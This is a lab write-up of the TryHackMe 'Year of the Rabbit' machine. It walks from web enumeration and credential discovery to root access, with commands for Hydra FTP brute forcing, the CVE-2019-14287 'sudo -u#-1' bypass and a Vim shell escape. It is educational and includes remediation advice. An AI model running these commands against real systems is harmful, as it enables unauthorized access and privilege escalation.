# Year of the Rabbit — TryHackMe Walkthrough

A walkthrough of the **Year of the Rabbit** room on TryHackMe, covering network reconnaissance, web application enumeration, information disclosure through a CSS comment, FTP credential discovery, and Linux privilege escalation. The initial web enumeration reveals a hidden PHP path in the site's stylesheet. A request to that path redirects to a hidden directory containing an image. Inspecting the image with `strings` reveals the FTP username `ftpuser`.

Hydra is then used to test the discovered username against FTP using a password list recovered from the image. Anonymous or authenticated FTP access reveals a file containing Brainfuck code. Decoding the program provides credentials for the `eli` account. After SSH access as `eli`, local enumeration reveals a hidden file containing a password clue for `gwendoline`. The `gwendoline` account can run a specific `vi` command through sudo with a rule that excludes root. The report uses the sudo `-u#-1` behavior associated with **CVE-2019-14287** to bypass that restriction and invoke Vim as root, then uses Vim's shell escape to obtain a root shell.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, usernames, passwords, and flags are lab-specific. Sensitive credentials and flag values are intentionally not repeated in this public write-up.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Year of the Rabbit |
| Difficulty | Easy |
| Operating System | Linux — Debian-based (Apache Debian service evidence) |
| Machine Type | Boot2Root |
| Primary Services | FTP (21), SSH (22), HTTP (80) |
| Web Server | Apache 2.4.10 (Debian) |
| Initial Information Disclosure | Hidden PHP path disclosed in CSS comment |
| FTP Username | `ftpuser` |
| Initial SSH User | `eli` |
| Subsequent User | `gwendoline` |
| Privilege Escalation | Sudo `vi` + CVE-2019-14287 |
| Final Access | Root |

## Scope

The assessment covers the target's exposed FTP, SSH, and HTTP services; web directory and stylesheet enumeration; the hidden PHP path disclosed in a CSS comment; image metadata/string inspection; FTP password discovery; Brainfuck source-code analysis; SSH access as `eli`; local discovery of a hidden password note; SSH access as `gwendoline`; and privilege escalation through the sudo rule governing `/usr/bin/vi`.

## Objectives

- Enumerate exposed ports and identify service versions.
- Enumerate the HTTP service with Gobuster.
- Inspect the site's CSS for comments and hidden paths.
- Follow the hidden PHP endpoint and identify the redirected directory.
- Download the image and inspect it with `strings`.
- Recover the FTP username from the image content.
- Use Hydra to test the FTP username against the provided password list.
- Connect to FTP and retrieve the Brainfuck source file.
- Decode the Brainfuck program to recover the `eli` credentials.
- Authenticate over SSH as `eli`.
- Locate the hidden password note and recover the `gwendoline` credentials.
- Authenticate over SSH as `gwendoline` and retrieve `user.txt`.
- Inspect sudo permissions and identify the restricted `vi` rule.
- Abuse the sudo `-u#-1` behavior associated with CVE-2019-14287.
- Escape from Vim to a root shell and retrieve `root.txt`.

## Skills & Tools

`Nmap` · `Gobuster` · `Burp Suite` · `CSS Enumeration` · `Information Disclosure` · `strings` · `FTP` · `Hydra` · `Brainfuck` · `SSH` · `Linux Enumeration` · `sudo` · `CVE-2019-14287` · `Vim` · `Linux Privilege Escalation`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Gobuster discovers /assets/
        |
        v
Inspect style.css with Burp Suite
        |
        v
CSS comment reveals hidden PHP path
        |
        v
Redirect to hidden directory
        |
        v
Download image and inspect with strings
        |
        v
Discover FTP username: ftpuser
        |
        v
Hydra FTP password testing
        |
        v
FTP access and download Brainfuck file
        |
        v
Decode Brainfuck source
        |
        v
SSH access as eli
        |
        v
Locate hidden password note
        |
        v
SSH access as gwendoline
        |
        v
Retrieve user.txt
        |
        v
sudo -l identifies restricted vi command
        |
        v
CVE-2019-14287 sudo -u#-1 bypass
        |
        v
Vim shell escape
        |
        v
Root shell and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies three relevant services:

| Port | Service | Observation |
|---|---|---|
| 21 | FTP | File-transfer service; targeted during credential discovery |
| 22 | SSH | Remote login service |
| 80 | HTTP | Apache 2.4.10 on Debian |

The HTTP service is the first focus because web enumeration reveals additional paths and information that later helps identify FTP credentials.

![Year of the Rabbit walkthrough evidence 01](assets/yearoftherabbit-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web root with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report discovers the `/assets/` directory. This directory contains the site's stylesheet, which is inspected in the next stage.

![Year of the Rabbit walkthrough evidence 02](assets/yearoftherabbit-stage-02.png)

### 3. Inspect the CSS with Burp Suite

Open the stylesheet:

```text
http://<TARGET_IP>/assets/style.css
```

Review the CSS source rather than only the rendered page. The report identifies a comment that contains a hidden PHP path:

```text
/sup3r_s3cr3t_fl4g.php
```

This is an information-disclosure clue embedded in a stylesheet comment. The report uses Burp Suite to inspect the request and response for the hidden endpoint.

![Year of the Rabbit walkthrough evidence 03](assets/yearoftherabbit-stage-03.png)

### 4. Follow the Hidden PHP Path

Request the hidden PHP resource:

```text
http://<TARGET_IP>/sup3r_s3cr3t_fl4g.php
```

The report shows that the endpoint redirects to a hidden directory. Follow the redirect and inspect the returned content. A picture is present at the destination, providing the next clue.

![Year of the Rabbit walkthrough evidence 04](assets/yearoftherabbit-stage-04.png)

### 5. Inspect the Image and Discover the FTP Username

Download the image from the hidden directory and inspect its printable strings:

```bash
wget http://<TARGET_IP>/<HIDDEN_DIRECTORY>/Hot_Babe.png
strings Hot_Babe.png
```

The report identifies the FTP username `ftpuser` in the image's embedded text. This username is used in the next FTP authentication stage.

![Year of the Rabbit walkthrough evidence 05](assets/yearoftherabbit-stage-05.png)

### 6. FTP Password Discovery with Hydra

The report uses a password list obtained from the image to test the discovered FTP username. Run Hydra against the FTP service:

```bash
hydra -l ftpuser -P <PASSWORD_LIST> ftp://<TARGET_IP>
```

The screenshot records a successful credential match. The recovered password is intentionally omitted from this public write-up.

![Year of the Rabbit walkthrough evidence 06](assets/yearoftherabbit-stage-06.png)

### 7. Connect to FTP and Retrieve the Brainfuck File

Connect to the FTP service using the discovered credentials:

```bash
ftp <TARGET_IP>
```

Authenticate as `ftpuser`, enumerate the available files, and download the file containing the Brainfuck program:

```text
ftp> ls
ftp> get <BRAIN_FUCK_FILE>
ftp> bye
```

The report shows the downloaded file and its encoded contents. The file is not a conventional readable script; it must be interpreted as Brainfuck to recover the embedded output.

![Year of the Rabbit walkthrough evidence 07](assets/yearoftherabbit-stage-07.png)

### 8. Review the Brainfuck Source

Inspect the downloaded file:

```bash
cat <BRAIN_FUCK_FILE>
```

The file contains Brainfuck instructions. The report uses an online Brainfuck compiler/interpreter to execute the program and reveal its output.

![Year of the Rabbit walkthrough evidence 08](assets/yearoftherabbit-stage-08.png)

### 9. Decode the Brainfuck Program

Paste the program into a Brainfuck interpreter or run it locally with a suitable interpreter. The output reveals credentials for the `eli` account.

The original report records the decoded username and password in the compiler output. The actual password is intentionally omitted here.

![Year of the Rabbit walkthrough evidence 09](assets/yearoftherabbit-stage-09.png)

The compiler output in the original report confirms the recovered credential pair:

![Year of the Rabbit walkthrough evidence 10](assets/yearoftherabbit-stage-10.png)

### 10. SSH Access as `eli`

Use the decoded credentials to authenticate over SSH:

```bash
ssh eli@<TARGET_IP>
```

Verify the session:

```bash
whoami
pwd
ls -la
```

The report confirms access as `eli`. A message from the system's root user points to another hidden location and suggests that a further secret is waiting to be found.

![Year of the Rabbit walkthrough evidence 11](assets/yearoftherabbit-stage-11.png)

### 11. Locate the Hidden Password Note

Follow the clue from the message and search the filesystem for the hidden directory or file. The report locates a concealed file under `/usr/games/`:

```bash
find / -type f -name '.*' 2>/dev/null
```

Inspect the discovered note:

```bash
cat /usr/games/s3cr3t/.th1s_m3ss4ag3_15_for_gw3nd0l1n3_0nly!
```

The file contains a password clue for the `gwendoline` account. The note contains a password hint for `gwendoline`. The recovered password is intentionally omitted from this public README.

![Year of the Rabbit walkthrough evidence 12](assets/yearoftherabbit-stage-12.png)

### 12. SSH Access as `gwendoline` and Retrieve the User Flag

Authenticate using the password discovered in the hidden note:

```bash
ssh gwendoline@<TARGET_IP>
```

Verify the account and inspect the home directory:

```bash
whoami
pwd
ls -la
cat user.txt
```

The report confirms access as `gwendoline` and retrieves the user flag. The flag value is intentionally omitted.

![Year of the Rabbit walkthrough evidence 13](assets/yearoftherabbit-stage-13.png)

## Privilege Escalation

### 13. Inspect Sudo Permissions

As `gwendoline`, enumerate the allowed sudo commands:

```bash
sudo -l
```

The report shows a rule allowing the user to run `/usr/bin/vi` against `/home/gwendoline/user.txt`, with a user specification that excludes root. This configuration is relevant to **CVE-2019-14287**, a sudo vulnerability involving the special user ID value `-1` (or its unsigned equivalent).

The vulnerability can allow a user to bypass a sudoers rule that excludes root when the affected sudo version and policy conditions are met. The report uses `-u#-1` to trigger this behavior.

![Year of the Rabbit walkthrough evidence 14](assets/yearoftherabbit-stage-14.png)

### 14. Exploit the Sudo User-ID Restriction

The report invokes the permitted Vim binary with the special user ID:

```bash
sudo -u#-1 /usr/bin/vi /home/gwendoline/user.txt
```

Once Vim opens, use its command mode to launch a shell:

```vim
:!/bin/bash
```

This technique depends on the target's vulnerable sudo version and the exact sudoers rule. It should not be assumed to work on patched systems.

![Year of the Rabbit walkthrough evidence 15](assets/yearoftherabbit-stage-15.png)

### 15. Verify Root Access and Retrieve the Root Flag

Verify the resulting identity:

```bash
whoami
id
```

Then read the root flag:

```bash
cat /root/root.txt
```

The final screenshot confirms a root shell and the root flag. The flag value is intentionally not repeated in this public write-up.

![Year of the Rabbit walkthrough evidence 16](assets/yearoftherabbit-stage-16.png)

The final evidence shows the root identity and root flag retrieval:

![Year of the Rabbit walkthrough evidence 17](assets/yearoftherabbit-stage-17.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Hidden endpoint disclosed in a CSS comment | Low | Reveals an otherwise unlinked application path |
| FTP username disclosed through image strings | Medium | Provides a valid username for targeted FTP authentication testing |
| FTP password recoverable through wordlist testing | High | Enables access to files on the FTP service |
| Brainfuck file contains credentials for `eli` | High | Exposes credentials through obfuscated source content |
| Hidden filesystem note discloses `gwendoline` password | High | Enables access to a second local account |
| Vulnerable sudo rule and CVE-2019-14287 condition | Critical | Allows bypass of a root-excluding sudo policy and execution of Vim with elevated privileges |
| Vim shell escape | Critical | Provides interactive command execution as the effective privileged user |

## Remediation Recommendations

- Remove sensitive paths and operational comments from public CSS and client-side assets.
- Treat all files served from the web root as public; do not store secrets or credentials in images or other static files.
- Disable FTP where possible and prefer secure alternatives such as SFTP.
- Enforce strong, unique credentials and rate-limit authentication attempts.
- Avoid using wordlists or weak passwords for service accounts; monitor repeated failed FTP logins.
- Do not store credentials in obfuscated source files or hidden filesystem notes.
- Remove plaintext passwords from user-accessible directories and rotate any credentials exposed during the assessment.
- Upgrade sudo to a version patched against CVE-2019-14287.
- Review sudoers rules and avoid granting access to interactive editors such as Vim.
- Apply least privilege and use narrowly scoped command wrappers where administrative file access is necessary.
- Monitor sudo execution, account changes, and unexpected privileged shell processes.

## References

- [TryHackMe — Year of the Rabbit](https://tryhackme.com/room/yearoftherabbit)
- [CVE-2019-14287 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2019-14287)
- [sudo Security Advisory — CVE-2019-14287](https://www.sudo.ws/security/advisories/minus_1_uid/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Burp Suite Documentation](https://portswigger.net/burp/documentation)
- [Hydra](https://github.com/vanhauser-thc/thc-hydra)
- [GNU Findutils](https://www.gnu.org/software/findutils/manual/)
- [Vim Documentation](https://www.vim.org/docs.php)

---

*All 17 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan, Gobuster results, CSS comment containing the hidden PHP path, Burp Suite request/redirect to the hidden directory, image strings revealing `ftpuser`, FTP password-list content, Hydra FTP result, FTP file retrieval, Brainfuck source, interpreter output, SSH session as `eli`, hidden password note, SSH session and user flag as `gwendoline`, sudo permissions, `sudo -u#-1` Vim invocation, root proof, and final root flag. Commands are copyable; target addresses and passwords are omitted or replaced with placeholders.*
